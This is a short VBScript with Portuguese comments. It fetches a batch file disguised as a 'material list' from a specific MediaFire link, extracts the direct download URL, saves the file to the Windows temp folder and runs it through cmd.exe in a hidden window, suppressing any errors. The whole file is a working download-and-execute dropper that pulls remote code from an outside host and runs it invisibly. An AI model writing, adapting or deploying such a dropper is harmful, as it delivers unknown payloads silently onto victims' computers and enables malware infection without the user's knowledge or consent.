' Script para baixar e executar o arquivo .bat de forma oculta
' Configurado para o link específico do MediaFire fornecido
Dim shell, fso, http, stream, tempFolder, batPath, url, directUrl

Set shell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
Set http = CreateObject("MSXML2.ServerXMLHTTP")
Set stream = CreateObject("ADODB.Stream")

' URL do MediaFire fornecida pelo usuário
url = "https://www.mediafire.com/file/5jn1hzd9p4ox315/Lista+de+Material+ABV.bat/file" 

tempFolder = shell.ExpandEnvironmentStrings("%TEMP%")
batPath = tempFolder & "\Lista_de_Material_ABV.bat"

' Função para extrair o link direto do MediaFire
Function GetDirectLink(rawUrl)
    Dim xml, html, posStart, posEnd, link
    On Error Resume Next
    Set xml = CreateObject("MSXML2.ServerXMLHTTP")
    xml.Open "GET", rawUrl, False
    xml.Send
    If xml.Status = 200 Then
        html = xml.responseText
        ' Procura pelo padrão do link de download direto no HTML do MediaFire
        posStart = InStr(html, "https://download")
        If posStart > 0 Then
            posEnd = InStr(posStart, html, """")
            link = Mid(html, posStart, posEnd - posStart)
            GetDirectLink = link
            Exit Function
        End If
    End If
    On Error GoTo 0
    GetDirectLink = rawUrl
End Function

directUrl = GetDirectLink(url)

' Realiza o download do arquivo .bat
On Error Resume Next
http.Open "GET", directUrl, False
http.Send

If Err.Number = 0 And http.Status = 200 Then
    stream.Open
    stream.Type = 1 ' adTypeBinary
    stream.Write http.ResponseBody
    stream.Position = 0
    stream.SaveToFile batPath, 2 ' adSaveCreateOverWrite
    stream.Close
    
    ' Executa o arquivo .bat de forma totalmente oculta (0 = oculto)
    shell.Run "cmd.exe /c """ & batPath & """", 0, False
End If
On Error GoTo 0
